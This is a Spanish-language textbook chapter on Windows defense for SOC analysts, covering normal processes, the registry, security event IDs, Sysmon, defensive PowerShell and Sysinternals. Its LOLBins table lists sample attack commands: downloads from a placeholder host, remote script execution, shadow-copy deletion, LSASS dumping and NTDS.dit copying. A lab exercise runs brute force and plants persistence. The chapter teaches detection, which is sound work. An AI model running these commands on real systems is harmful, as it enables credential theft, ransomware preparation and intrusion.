# Capítulo 9. Windows para defensores

**Nivel:** 🟢 Principiante → 🟡 Intermedio · **Tiempo estimado:** 10 horas · **Certificaciones relacionadas:** CompTIA A+, Security+, CySA+, BTL1, SC-200, GCIH, GCFE

## Lo que aprenderás

- Los **procesos normales** de Windows y cómo reconocer a un impostor («conocer lo normal para encontrar el mal»).
- **Cuentas, SID, tokens, niveles de integridad y UAC**.
- El **Registro**: estructura y claves que todo analista debe conocer.
- Los **registros de eventos** (Security, System, PowerShell, Sysmon) y los **Event IDs** imprescindibles.
- **PowerShell** para defensores: consultar eventos, procesos, servicios, tareas, red.
- Las herramientas **Sysinternals**: Process Explorer, Autoruns, Procmon, TCPView, Sigcheck.
- **LOLBins**: cómo los atacantes usan las herramientas del propio Windows.

> 📌 **Clave.** Alrededor del 70 % de los equipos de escritorio del mundo y la inmensa mayoría de las redes corporativas giran en torno a **Windows y Active Directory**. Es, con diferencia, el terreno donde más trabajará un analista SOC.

---

## 9.1 «Conoce lo normal para encontrar el mal»

Este lema (popularizado por el póster *Hunt Evil* de SANS) resume la técnica más útil del analista: si sabes **cómo es un sistema sano**, lo anómalo salta a la vista.

### El árbol de procesos normal de Windows

![Procesos legítimos de Windows y sus padres](img/windows-procesos-normales.svg)

| Proceso | Ruta legítima | Padre normal | Instancias | Usuario | Señales de alarma |
|---|---|---|---|---|---|
| **System** (PID 4) | — (kernel) | Ninguno (PID 0) | 1 | SYSTEM | — |
| **smss.exe** | `C:\Windows\System32` | System | 1 (+ hijos temporales por sesión) | SYSTEM | Otra ruta, más instancias persistentes |
| **csrss.exe** | `C:\Windows\System32` | smss.exe (que termina) → aparece «sin padre» | 1 por sesión (2+) | SYSTEM | Ruta distinta, nombre parecido (`cssrs.exe`) |
| **wininit.exe** | `C:\Windows\System32` | smss.exe (termina) | 1 | SYSTEM | Más de una instancia |
| **winlogon.exe** | `C:\Windows\System32` | smss.exe (termina) | 1 por sesión | SYSTEM | Claves `Userinit`/`Shell` del registro modificadas |
| **services.exe** | `C:\Windows\System32` | wininit.exe | **1** | SYSTEM | Más de uno, otro padre |
| **lsass.exe** | `C:\Windows\System32` | wininit.exe | **1** | SYSTEM | Más de uno, otro padre, **procesos que lo abren** (volcado de credenciales) |
| **svchost.exe** | `C:\Windows\System32` | **services.exe** | Muchas | SYSTEM, LOCAL SERVICE, NETWORK SERVICE, usuario | Padre distinto de services.exe; sin `-k`; ruta distinta; usuario raro |
| **lsaiso.exe** | `C:\Windows\System32` | wininit.exe | 0–1 (solo con Credential Guard) | SYSTEM | — |
| **RuntimeBroker.exe**, **taskhostw.exe** | `C:\Windows\System32` | svchost.exe | Varias | Usuario | — |
| **userinit.exe** | `C:\Windows\System32` | winlogon.exe (termina tras lanzar explorer) | 0 normalmente | Usuario | Sigue ejecutándose |
| **explorer.exe** | `C:\Windows` | userinit.exe (termina) → «sin padre» | 1 por usuario | Usuario | Ruta distinta (`C:\Windows\System32\explorer.exe` o `%TEMP%`), conexiones de red raras |

> 🔍 **Detección — técnicas de impostores.**
> - **Masquerading** (T1036): nombres casi iguales (`scvhost.exe`, `lsasss.exe`, `svch0st.exe`) o nombre correcto en **ruta incorrecta** (`C:\Users\Public\svchost.exe`).
> - **Process injection / hollowing** (T1055): un proceso legítimo (`svchost.exe`, `rundll32.exe`) con memoria inyectada. Se detecta por comportamiento (conexiones de red raras, hilos en memoria no respaldada por fichero) con EDR o forense de memoria.
> - **PPID spoofing** (T1134.004): falsificar el padre aparente. Sysmon y EDR modernos registran el padre real en muchos casos.

---

## 9.2 Cuentas, SID, tokens y UAC

### Tipos de cuentas

| Cuenta | Descripción |
|---|---|
| **Administrator** (RID 500) | Administrador local integrado (desactivado por defecto en clientes) |
| **Guest** (RID 501) | Invitado (desactivado) |
| **SYSTEM** (`S-1-5-18`) | Cuenta del sistema operativo: **más poder que un administrador** en el equipo local |
| **LOCAL SERVICE** (`S-1-5-19`) / **NETWORK SERVICE** (`S-1-5-20`) | Cuentas de servicio con pocos privilegios |
| Usuarios locales | En la base de datos **SAM** del equipo |
| Usuarios de dominio | En **Active Directory** (cap. 11) |
| Cuentas de servicio administradas (**gMSA**, **dMSA**) | Contraseñas automáticas largas gestionadas por AD |

### SID

Cada cuenta y grupo tiene un **SID** (*Security Identifier*) único: `S-1-5-21-3623811015-3361044348-30300820-1013`. La parte final es el **RID**: `500` = administrador, `512` = *Domain Admins*, `513` = *Domain Users*, `519` = *Enterprise Admins*, `1000+` = cuentas creadas.

```powershell
PS C:\> whoami /user /groups /priv
PS C:\> Get-LocalUser | Select Name,Enabled,LastLogon
PS C:\> Get-LocalGroupMember Administrators
```

### Tokens de acceso y privilegios

Al iniciar sesión, Windows crea un **token de acceso** con tu SID, tus grupos y tus **privilegios**. Cada proceso que lanzas hereda una copia. Algunos privilegios son peligrosos en malas manos:

| Privilegio | Permite | Abuso típico |
|---|---|---|
| `SeDebugPrivilege` | Abrir y depurar cualquier proceso | Leer la memoria de **LSASS** (Mimikatz) |
| `SeImpersonatePrivilege` | Suplantar tokens de clientes | Escalada a SYSTEM desde cuentas de servicio (familia de ataques «Potato») |
| `SeBackupPrivilege` / `SeRestorePrivilege` | Leer/escribir cualquier fichero ignorando permisos | Copiar `SAM`, `SYSTEM`, `NTDS.dit` |
| `SeTakeOwnershipPrivilege` | Tomar posesión de objetos | Modificar ficheros protegidos |
| `SeLoadDriverPrivilege` | Cargar drivers | BYOVD |

### Niveles de integridad y UAC

Windows etiqueta procesos y objetos con un **nivel de integridad** (*Mandatory Integrity Control*): **Bajo** (navegador en modo protegido), **Medio** (usuario estándar), **Alto** (administrador elevado), **Sistema**. Un proceso no puede escribir en objetos de nivel superior.

**UAC** (*User Account Control*): aunque seas administrador, tus programas se ejecutan con un token **filtrado** de integridad media; para usar el poder de administrador hay que **elevar** (la ventana «¿Quieres permitir que esta aplicación haga cambios?»).

> ⚠️ **Cuidado.** UAC **no es un límite de seguridad** según Microsoft: existen decenas de técnicas de *UAC bypass* (T1548.002). La defensa real es que los usuarios **no sean administradores locales** (y, si hace falta elevar, usar LAPS o soluciones de gestión de privilegios en el endpoint, cap. 10 y 33).

---

## 9.3 El Registro de Windows

El **Registro** es la gran base de datos jerárquica de configuración de Windows. Para un defensor es esencial: allí viven la **persistencia**, la configuración de seguridad y muchos **artefactos forenses**.

| Clave raíz | Contenido | Fichero en disco |
|---|---|---|
| **HKLM** (`HKEY_LOCAL_MACHINE`) | Configuración del equipo | `C:\Windows\System32\config\SYSTEM`, `SOFTWARE`, `SAM`, `SECURITY` |
| **HKCU** (`HKEY_CURRENT_USER`) | Configuración del usuario actual | `C:\Users\<usuario>\NTUSER.DAT` |
| **HKU** (`HKEY_USERS`) | Todos los perfiles cargados | |
| **HKCR** | Asociaciones de ficheros, COM | Combinación de HKLM y HKCU `\Software\Classes` (`UsrClass.dat`) |
| **HKCC** | Perfil de hardware actual | |

### Claves de persistencia que debes saber de memoria

| Clave | Para qué la usan |
|---|---|
| `HKLM\Software\Microsoft\Windows\CurrentVersion\Run` y `RunOnce` | Programas al iniciar (todos los usuarios) |
| `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` y `RunOnce` | Programas al iniciar (usuario; **no requiere admin**) |
| `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon` (`Userinit`, `Shell`) | Lo que se ejecuta al iniciar sesión |
| `HKLM\System\CurrentControlSet\Services\` | **Servicios** y drivers |
| `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<exe>` (`Debugger`) | Secuestrar la ejecución de un programa (p. ej., `sethc.exe` → cmd en la pantalla de login) |
| `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Windows` (`AppInit_DLLs`) | Cargar DLL en procesos |
| `HKCU\Software\Classes\CLSID\...` | **COM hijacking** |
| `HKLM\System\CurrentControlSet\Control\Lsa` (`Security Packages`, `Notification Packages`) | DLL cargadas por LSASS (robo de contraseñas) |
| Carpeta *Inicio*: `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` | Accesos directos que se ejecutan al iniciar sesión |

```powershell
PS C:\> Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Run
PS C:\> Get-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run
PS C:\> reg query "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell
```

> 💡 **Mejor que revisar claves a mano:** **Autoruns** de Sysinternals enumera **todos** los puntos de autoarranque conocidos (cientos), verifica firmas y consulta VirusTotal. Es la herramienta número uno para buscar persistencia (sección 9.7).

---

## 9.4 Los registros de eventos (Event Logs)

Windows registra eventos en ficheros `.evtx` en `C:\Windows\System32\winevt\Logs\`. Se consultan con el **Visor de eventos** (`eventvwr.msc`), con PowerShell (`Get-WinEvent`) o, en una empresa, en el **SIEM**.

| Registro | Contenido |
|---|---|
| **Security** | Autenticación, gestión de cuentas, accesos a objetos, cambios de políticas, creación de procesos (si se audita). **Solo lo escribe LSASS** |
| **System** | Servicios, drivers, arranques/apagados |
| **Application** | Aplicaciones |
| **Microsoft-Windows-Sysmon/Operational** | Sysmon (si está instalado) |
| **Microsoft-Windows-PowerShell/Operational** | Bloques de script de PowerShell (4104) |
| **Microsoft-Windows-TaskScheduler/Operational** | Tareas programadas |
| **Microsoft-Windows-Windows Defender/Operational** | Detecciones del antivirus |
| **Microsoft-Windows-TerminalServices-*** | Sesiones RDP |
| **Microsoft-Windows-WMI-Activity/Operational** | Actividad WMI (suscripciones persistentes) |
| **Microsoft-Windows-Bits-Client/Operational** | Transferencias BITS (descargas encubiertas) |

### Los Event IDs imprescindibles

Esta tabla es la que más vas a consultar en tu carrera (versión ampliada en el **Apéndice B**):

| ID | Registro | Significado | Por qué importa |
|---|---|---|---|
| **4624** | Security | Inicio de sesión **correcto** | Quién entró, cómo (tipo de logon), desde dónde |
| **4625** | Security | Inicio de sesión **fallido** | Fuerza bruta, *password spraying* |
| **4634 / 4647** | Security | Cierre de sesión | Duración de sesiones |
| **4648** | Security | Inicio de sesión con **credenciales explícitas** (`runas`, conexiones con otra cuenta) | Movimiento lateral |
| **4672** | Security | **Privilegios especiales** asignados al iniciar sesión (cuenta administrativa) | Uso de cuentas privilegiadas |
| **4688** | Security | **Creación de proceso** (con línea de comandos si se activa) | Ejecución |
| **4697** / **7045** | Security / System | **Servicio instalado** | Persistencia, PsExec |
| **4698 / 4702** | Security | **Tarea programada** creada / modificada | Persistencia |
| **4720** | Security | Cuenta de usuario **creada** | Persistencia |
| **4722 / 4725 / 4726** | Security | Cuenta habilitada / deshabilitada / eliminada | |
| **4728 / 4732 / 4756** | Security | Miembro añadido a grupo global / local / universal **de seguridad** | ¡Alguien añadido a *Domain Admins* o *Administradores*! |
| **4738** | Security | Cuenta modificada | |
| **4740** | Security | Cuenta **bloqueada** | Fuerza bruta |
| **4768** | Security (DC) | Solicitud de **TGT Kerberos** | Autenticación en el dominio; AS-REP roasting |
| **4769** | Security (DC) | Solicitud de **ticket de servicio** (TGS) | **Kerberoasting** (cifrado RC4 `0x17`) |
| **4771** | Security (DC) | Preautenticación Kerberos fallida | Fuerza bruta contra Kerberos |
| **4776** | Security | Validación de credenciales **NTLM** | Fuerza bruta NTLM, pass-the-hash |
| **4662** | Security (DC) | Operación sobre un objeto de AD | **DCSync** (con GUID de replicación) |
| **5140 / 5145** | Security | Acceso a recurso compartido (y a fichero concreto) | Movimiento lateral, ransomware recorriendo recursos |
| **1102** | Security | **Registro de auditoría borrado** | ¡Antiforense! Siempre investigar |
| **104** | System | Un registro (no Security) borrado | Antiforense |
| **4104** | PowerShell/Operational | **Bloque de script** ejecutado | Ver el código PowerShell real, incluso desofuscado |
| **4103** | PowerShell/Operational | Registro de módulos / *pipeline* | |
| **1116 / 1117** | Defender/Operational | Malware detectado / acción tomada | |
| **5001** | Defender/Operational | Protección en tiempo real **desactivada** | Evasión de defensas |

### Tipos de inicio de sesión (Logon Type) en el 4624/4625

| Tipo | Nombre | Ejemplo |
|---|---|---|
| **2** | Interactive | En la consola física (o `runas`) |
| **3** | Network | Acceso a recurso compartido SMB, la mayoría de accesos remotos (incluido PsExec, WMI) |
| **4** | Batch | Tareas programadas |
| **5** | Service | Arranque de servicios |
| **7** | Unlock | Desbloqueo de la pantalla |
| **8** | NetworkCleartext | Credenciales en claro por la red (IIS Basic, PowerShell con CredSSP) |
| **9** | NewCredentials | `runas /netonly` (típico también de herramientas de ataque) |
| **10** | RemoteInteractive | **RDP** |
| **11** | CachedInteractive | Con credenciales en caché (portátil sin conexión al DC) |

> 💡 **Analogía.** El evento 4624 es la **tarjeta de fichar**: dice quién entró, a qué hora, por qué puerta (tipo de logon) y desde qué edificio (IP/equipo de origen). El 4625 es el torno que pita porque la tarjeta no vale. Muchos pitidos seguidos desde la misma puerta = alguien probando tarjetas.

### Códigos de fallo del 4625 (campo *Status/SubStatus*)

| Código | Significado |
|---|---|
| `0xC000006A` | Contraseña incorrecta (el usuario existe) |
| `0xC0000064` | El usuario **no existe** |
| `0xC0000234` | Cuenta bloqueada |
| `0xC0000072` | Cuenta deshabilitada |
| `0xC000006F` | Fuera del horario permitido |
| `0xC0000071` | Contraseña caducada |
| `0xC0000193` | Cuenta caducada |
| `0xC0000133` | Diferencia de hora con el DC |

![Visor de eventos mostrando fallos 4625](capturas/gui-visor-eventos-4625.png)

---

## 9.5 Sysmon en profundidad

Sysmon (instalado en el capítulo 6) genera eventos mucho más ricos que el registro de seguridad nativo:

| ID Sysmon | Evento | Uso |
|---|---|---|
| **1** | Creación de proceso (con **línea de comandos, hashes, padre, usuario, GUID**) | El evento más valioso |
| **3** | Conexión de red (proceso → IP:puerto) | C2, movimiento lateral |
| **5** | Proceso terminado | |
| **6** | Driver cargado | BYOVD, rootkits |
| **7** | Imagen (DLL) cargada | *DLL hijacking/sideloading* |
| **8** | `CreateRemoteThread` | **Inyección** de código |
| **10** | Acceso a proceso (**ProcessAccess**) | Acceso a **lsass.exe** → robo de credenciales |
| **11** | Fichero creado | Descargas, *droppers*, notas de rescate |
| **12/13/14** | Registro: clave creada/borrada, valor modificado, renombrado | Persistencia |
| **15** | Flujo de datos alternativo creado (`Zone.Identifier`) | Descargas de Internet |
| **17/18** | Tuberías con nombre (*named pipes*) creada / conectada | Cobalt Strike y otros C2 usan *pipes* característicos |
| **19/20/21** | Suscripciones WMI | Persistencia WMI |
| **22** | **Consulta DNS** (proceso → dominio) | C2, DGA |
| **23 / 26** | Fichero borrado (archivado / registrado) | Antiforense |
| **25** | Manipulación de proceso (*hollowing*, *herpaderping*) | Evasión |
| **27/28** | Bloqueo de ejecutables / *shredding* | Prevención |
| **29** | Detección de ejecutable creado | |

Ejemplo de evento Sysmon 1 (simplificado):

```xml
<EventID>1</EventID>
<Data Name="UtcTime">2026-12-07 10:22:04.913</Data>
<Data Name="Image">C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe</Data>
<Data Name="CommandLine">powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4A...</Data>
<Data Name="User">EMPRESA\agarcia</Data>
<Data Name="IntegrityLevel">Medium</Data>
<Data Name="Hashes">SHA256=9785001B0DCF755EDDB8AF294A373C0B87B2498660F724E76C4D53F9C217C7A3</Data>
<Data Name="ParentImage">C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE</Data>
<Data Name="ParentCommandLine">"WINWORD.EXE" /n "C:\Users\agarcia\Downloads\Factura_8812.docm"</Data>
```

Con un solo evento sabes: **quién** (agarcia), **qué** (PowerShell oculto con comando codificado), **desde dónde** (Word abriendo un `.docm` descargado). Es un incidente de libro.

---

## 9.6 PowerShell para defensores

PowerShell es el lenguaje de administración de Windows (y, en su versión 7, multiplataforma). Trabaja con **objetos**, no con texto, lo que lo hace muy potente.

### Lo básico

| Concepto | Ejemplo |
|---|---|
| Cmdlets *Verbo-Sustantivo* | `Get-Process`, `Stop-Service`, `New-LocalUser` |
| Ayuda | `Get-Help Get-WinEvent -Examples`, `Get-Command *event*` |
| Tubería de objetos | `Get-Process \| Where-Object CPU -gt 100 \| Sort-Object CPU -Descending` |
| Seleccionar propiedades | `Select-Object Name,Id,Path` |
| Formatos | `Format-Table -AutoSize`, `Format-List *`, `Export-Csv`, `ConvertTo-Json`, `Out-GridView` |
| Variables | `$procs = Get-Process` |
| Alias | `ls` = `Get-ChildItem`, `ps` = `Get-Process`, `?` = `Where-Object`, `%` = `ForEach-Object` |

### Comandos defensivos esenciales

```powershell
# --- Procesos con ruta, línea de comandos y padre
Get-CimInstance Win32_Process |
  Select-Object ProcessId, ParentProcessId, Name, ExecutablePath, CommandLine |
  Sort-Object ProcessId | Format-Table -AutoSize

# --- Procesos cuya ruta NO está en Windows ni Program Files
Get-Process | Where-Object { $_.Path -and $_.Path -notmatch '^C:\\(Windows|Program Files)' } |
  Select-Object Name, Id, Path

# --- Firma digital de los ejecutables en ejecución
Get-Process | Where-Object Path | ForEach-Object {
  $s = Get-AuthenticodeSignature $_.Path
  [pscustomobject]@{Name=$_.Name; Path=$_.Path; Firma=$s.Status; Firmante=$s.SignerCertificate.Subject}
} | Where-Object Firma -ne 'Valid'

# --- Conexiones de red con el proceso
Get-NetTCPConnection -State Established |
  Select-Object LocalAddress,LocalPort,RemoteAddress,RemotePort,OwningProcess,
    @{n='Proceso';e={(Get-Process -Id $_.OwningProcess).Name}}

# --- Servicios: ruta del binario y cuenta
Get-CimInstance Win32_Service | Select-Object Name, State, StartMode, StartName, PathName |
  Where-Object PathName -notmatch 'C:\\Windows\\system32\\svchost.exe'

# --- Tareas programadas que no son de Microsoft
Get-ScheduledTask | Where-Object TaskPath -notlike '\Microsoft\*' |
  Select-Object TaskName, TaskPath, State, @{n='Accion';e={$_.Actions.Execute + ' ' + $_.Actions.Arguments}}

# --- Suscripciones WMI persistentes (técnica T1546.003)
Get-CimInstance -Namespace root\subscription -ClassName __EventFilter
Get-CimInstance -Namespace root\subscription -ClassName CommandLineEventConsumer
Get-CimInstance -Namespace root\subscription -ClassName __FilterToConsumerBinding

# --- Usuarios y administradores locales
Get-LocalUser | Select Name, Enabled, LastLogon, PasswordLastSet
Get-LocalGroupMember -Group Administrators

# --- Ficheros creados en las últimas 24 h en carpetas de usuario
Get-ChildItem C:\Users\*\AppData, C:\Users\*\Downloads, C:\ProgramData -Recurse -File -ErrorAction SilentlyContinue |
  Where-Object CreationTime -gt (Get-Date).AddDays(-1) | Select FullName, CreationTime, Length

# --- Hash de un fichero
Get-FileHash C:\Users\Public\update.exe -Algorithm SHA256
```

### Consultar eventos con Get-WinEvent

```powershell
# Últimos 20 fallos de inicio de sesión
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625} -MaxEvents 20

# Fallos de las últimas 24 h, agrupados por cuenta e IP de origen
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625; StartTime=(Get-Date).AddDays(-1)} |
  ForEach-Object {
    $x = [xml]$_.ToXml()
    [pscustomobject]@{
      Hora   = $_.TimeCreated
      Cuenta = ($x.Event.EventData.Data | ? Name -eq 'TargetUserName').'#text'
      IP     = ($x.Event.EventData.Data | ? Name -eq 'IpAddress').'#text'
      Tipo   = ($x.Event.EventData.Data | ? Name -eq 'LogonType').'#text'
      Estado = ($x.Event.EventData.Data | ? Name -eq 'SubStatus').'#text'
    }
  } | Group-Object Cuenta, IP | Sort-Object Count -Descending | Select-Object Count, Name

# Inicios de sesión RDP (4624 tipo 10)
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} |
  Where-Object { $_.Properties[8].Value -eq 10 } |
  Select-Object TimeCreated, @{n='Usuario';e={$_.Properties[5].Value}}, @{n='IP';e={$_.Properties[18].Value}}

# Sysmon: procesos hijos de Office
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=1} |
  Where-Object { $_.Message -match 'ParentImage: .*\\(WINWORD|EXCEL|POWERPNT|OUTLOOK)\.EXE' } |
  Select-Object TimeCreated, Message

# Bloques de PowerShell sospechosos
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104} |
  Where-Object { $_.Message -match 'DownloadString|IEX|FromBase64String|Invoke-Mimikatz|AmsiUtils' } |
  Select-Object TimeCreated, @{n='Script';e={$_.Message.Substring(0,[Math]::Min(300,$_.Message.Length))}}

# ¿Alguien ha borrado el registro de seguridad?
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=1102} -ErrorAction SilentlyContinue
```

![Agrupando fallos 4625 con PowerShell](capturas/ps-4625-agrupado.svg)

> 💡 **XPath** permite filtros aún más precisos (y es lo que usan las suscripciones de reenvío de eventos):
> ```powershell
> Get-WinEvent -LogName Security -FilterXPath "*[System[EventID=4624] and EventData[Data[@Name='LogonType']='10']]"
> ```

### PowerShell y seguridad

| Mecanismo | Qué hace |
|---|---|
| **Execution Policy** | Restringe la ejecución de scripts. **No es una medida de seguridad** (se salta con `-ExecutionPolicy Bypass`); es una protección contra errores |
| **Script Block Logging (4104)** | Registra el código ejecutado, incluso tras desofuscar. **Imprescindible** |
| **Module Logging (4103)** y **Transcription** | Registran el *pipeline* y toda la sesión en ficheros de texto |
| **AMSI** (*Antimalware Scan Interface*) | Permite al antivirus inspeccionar scripts (PowerShell, VBScript, JScript, macros de Office) **justo antes de ejecutarse**, ya desofuscados |
| **Constrained Language Mode** | Limita las funciones peligrosas del lenguaje; se activa con **WDAC/AppLocker** (cap. 10) |
| **PowerShell v2** | Versión antigua sin AMSI ni registro de bloques: **desinstálala** (atacantes usan `powershell -version 2` para evadir) |
| **JEA** (*Just Enough Administration*) | Puntos de conexión remotos que permiten solo comandos concretos |

---

## 9.7 Sysinternals: la caja de herramientas del analista

**Sysinternals** (Mark Russinovich, Microsoft) es un conjunto gratuito de herramientas avanzadas. Descárgalas de <https://learn.microsoft.com/sysinternals> o úsalas directamente desde `\\live.sysinternals.com\tools`.

| Herramienta | Para qué |
|---|---|
| **Process Explorer** | Administrador de tareas avanzado: árbol de procesos, DLLs, *handles*, firmas, VirusTotal, cadenas en memoria |
| **Autoruns** | **Todos** los puntos de autoarranque (persistencia); oculta lo firmado por Microsoft; compara con una línea base |
| **Process Monitor (Procmon)** | Registra en tiempo real accesos a ficheros, registro, red y procesos (ideal para entender qué hace un programa) |
| **TCPView** | Conexiones de red en tiempo real con su proceso |
| **Sigcheck** | Verifica firmas y consulta VirusTotal; lista ficheros sin firmar |
| **Sysmon** | Telemetría avanzada (sección 9.5) |
| **PsExec** | Ejecución remota (¡también la usan los atacantes para movimiento lateral!) |
| **Strings** | Extrae cadenas de texto de binarios |
| **AccessChk** | Permisos efectivos sobre ficheros, servicios, registro |
| **ProcDump** | Volcados de memoria de procesos (y los atacantes lo usan contra LSASS) |
| **Handle**, **ListDLLs**, **LogonSessions**, **PsLoggedOn** | Investigación |

![Process Explorer con un proceso sospechoso resaltado](capturas/gui-process-explorer.png)

```powershell
# Autoruns en línea de comandos: todos los autoarranques, verificando firmas, en CSV
PS C:\Tools> .\autorunsc64.exe -accepteula -a * -c -h -s -m > autoruns.csv
# Ficheros sin firmar en System32 (no debería haber casi ninguno)
PS C:\Tools> .\sigcheck64.exe -accepteula -u -e C:\Windows\System32
```

---

## 9.8 LOLBins: el atacante usa tus herramientas

Los **LOLBins** (*Living Off the Land Binaries*) son programas legítimos de Windows, firmados por Microsoft, que los atacantes usan para descargar, ejecutar o esconder código sin traer herramientas propias (más difícil de detectar por antivirus tradicional). El proyecto **LOLBAS** (<https://lolbas-project.github.io>) los cataloga.

| Binario | Uso legítimo | Abuso típico | Ejemplo de comando malicioso |
|---|---|---|---|
| `powershell.exe` | Administración | Todo | `powershell -enc ...` |
| `certutil.exe` | Gestión de certificados | **Descargar** y decodificar ficheros | `certutil -urlcache -split -f http://x/a.exe a.exe` |
| `bitsadmin.exe` | Transferencias BITS | Descargas persistentes | `bitsadmin /transfer j /download /priority high http://x/a.exe C:\a.exe` |
| `mshta.exe` | Aplicaciones HTA | Ejecutar scripts remotos | `mshta http://x/a.hta` |
| `rundll32.exe` | Ejecutar funciones de DLL | Ejecutar DLL maliciosas | `rundll32.exe C:\Users\Public\a.dll,Start` |
| `regsvr32.exe` | Registrar DLL | Ejecutar scriptlets remotos (*Squiblydoo*) | `regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll` |
| `wmic.exe` | Consultas WMI (obsoleto) | Ejecución remota, reconocimiento | `wmic /node:10.10.0.20 process call create "cmd /c ..."` |
| `msiexec.exe` | Instalar MSI | Instalar MSI remotos | `msiexec /q /i http://x/a.msi` |
| `schtasks.exe` | Tareas | Persistencia | `schtasks /create /tn Update /tr C:\a.exe /sc onlogon` |
| `vssadmin.exe` / `wmic shadowcopy` | Instantáneas de volumen | **Borrar copias** antes del ransomware | `vssadmin delete shadows /all /quiet` |
| `wbadmin.exe`, `bcdedit.exe` | Copias / arranque | Desactivar recuperación | `bcdedit /set {default} recoveryenabled no` |
| `ntdsutil.exe` | Mantenimiento de AD | **Copiar NTDS.dit** | `ntdsutil "ac i ntds" "ifm" "create full C:\x" q q` |
| `comsvcs.dll` (con rundll32) | Componentes COM+ | **Volcar LSASS** | `rundll32 comsvcs.dll, MiniDump <PID> C:\x.dmp full` |
| `nltest.exe`, `net.exe`, `whoami`, `ipconfig`, `systeminfo` | Diagnóstico | **Reconocimiento** | `nltest /domain_trusts`, `net group "domain admins" /domain` |

> 🔍 **Detección.** Para LOLBins no sirve «bloquear el fichero» (son del sistema). Se detecta el **contexto**: línea de comandos (URLs en `certutil`, `-enc` en PowerShell, `delete shadows`), proceso padre (Word → `mshta`), conexiones de red de binarios que normalmente no navegan (`rundll32`, `regsvr32`), y **ráfagas de reconocimiento** (`whoami`, `net group`, `nltest` seguidos en pocos segundos). Lo veremos con reglas Sigma en el capítulo 26.

---

## 9.9 Práctica integrada

> 🧪 **Práctica 9.1 — Línea base de procesos.** En WS01, abre Process Explorer, guarda una captura del árbol de procesos «limpio» y comprueba con la tabla 9.1 que cada proceso del sistema tiene el padre, la ruta y el número de instancias correctos. Activa la columna *Verified Signer* y *VirusTotal*.

> 🧪 **Práctica 9.2 — Caza de persistencia.**
> 1. Crea persistencia «de ataque» en WS01 (como usuario normal):
>    ```powershell
>    New-ItemProperty -Path HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name "OneDriveUpdate" -Value "C:\Users\Public\upd.exe"
>    schtasks /create /tn "GoogleUpdateTaskUserX" /tr "powershell -w hidden -c calc" /sc onlogon
>    ```
> 2. Detéctala con **Autoruns** (ojo: ¿qué columnas delatan la entrada falsa?) y con los comandos de la sección 9.6.
> 3. Busca los eventos generados: Sysmon 13 (registro) y 4698 (tarea creada). ¿Aparecieron en Wazuh?
> 4. Limpia ambas entradas.

> 🧪 **Práctica 9.3 — Analiza la fuerza bruta.** Desde ATK01, lanza intentos de login SMB fallidos contra WS01 (p. ej., con `nxc smb 10.10.0.21 -u agarcia -p lista.txt` en tu laboratorio). Después, en WS01, usa el script de agrupación de 4625: ¿qué *SubStatus* aparece? ¿Qué *Logon Type*? Si añades un usuario inexistente, ¿cambia el código?

## Resumen

- **Conoce lo normal**: `services.exe` (1, padre wininit), `lsass.exe` (1, padre wininit), `svchost.exe` (padre services.exe), rutas en `System32`.
- **SID**, **tokens**, **privilegios** (`SeDebug`, `SeImpersonate`) y **niveles de integridad**; UAC no es un límite de seguridad.
- El **Registro** guarda configuración, persistencia (`Run`, `Winlogon`, `Services`, `IFEO`, COM) y artefactos forenses.
- Event IDs clave: **4624/4625** (con *Logon Type* y *SubStatus*), **4672**, **4688**, **4697/7045**, **4698**, **4720**, **4728/4732/4756**, **4768/4769/4776**, **1102**, **4104**.
- **Sysmon** (1, 3, 7, 8, 10, 11, 13, 22…) es la telemetría de referencia en Windows.
- **PowerShell** (`Get-WinEvent -FilterHashtable`, `Get-CimInstance`) y **Sysinternals** (Process Explorer, Autoruns, Procmon) son tus herramientas diarias.
- Los atacantes «viven del terreno» con **LOLBins**: se detectan por contexto y comportamiento.

## Autoevaluación

1. Ves dos procesos `lsass.exe`, uno en `C:\Windows\Temp`. ¿Qué piensas?
2. ¿Qué *Logon Type* tiene un acceso por RDP? ¿Y un acceso a una carpeta compartida?
3. Un 4625 con *SubStatus* `0xC0000064` repetido con cientos de nombres distintos desde la misma IP. ¿Qué está pasando?
4. ¿Qué evento Sysmon usarías para detectar un volcado de memoria de LSASS?
5. ¿Por qué hay que desinstalar PowerShell v2?
6. ¿Qué hace `vssadmin delete shadows /all /quiet` y por qué es una alarma roja?
7. ¿Qué herramienta de Sysinternals usarías para buscar todos los mecanismos de persistencia de un equipo?

<details>
<summary><strong>Soluciones</strong></summary>

1. Que el segundo es un impostor (*masquerading*): `lsass.exe` legítimo es único y está en `System32`. Investigar y aislar.
2. RDP: tipo **10**. Carpeta compartida: tipo **3**.
3. Enumeración de usuarios / fuerza bruta con nombres de usuario inexistentes (`0xC0000064` = el usuario no existe).
4. **Sysmon 10** (ProcessAccess) con `TargetImage` = `lsass.exe` y permisos de acceso sospechosos (p. ej., `0x1010`, `0x1FFFFF`).
5. Porque no soporta AMSI ni el registro de bloques de script: permite ejecutar PowerShell sin dejar rastro ni inspección.
6. Borra todas las instantáneas de volumen (copias de seguridad locales de Windows) para impedir la recuperación: es un paso típico justo antes de que el ransomware cifre (T1490).
7. **Autoruns**.
</details>

## Referencias

- SANS, póster *Hunt Evil* y *Windows Forensic Analysis*.
- Microsoft Learn, *Audit Policy Recommendations* y *Events to Monitor* (Appendix L).
- Sysinternals: <https://learn.microsoft.com/sysinternals> · Sysmon config de SwiftOnSecurity y Olaf Hartong.
- LOLBAS Project: <https://lolbas-project.github.io>
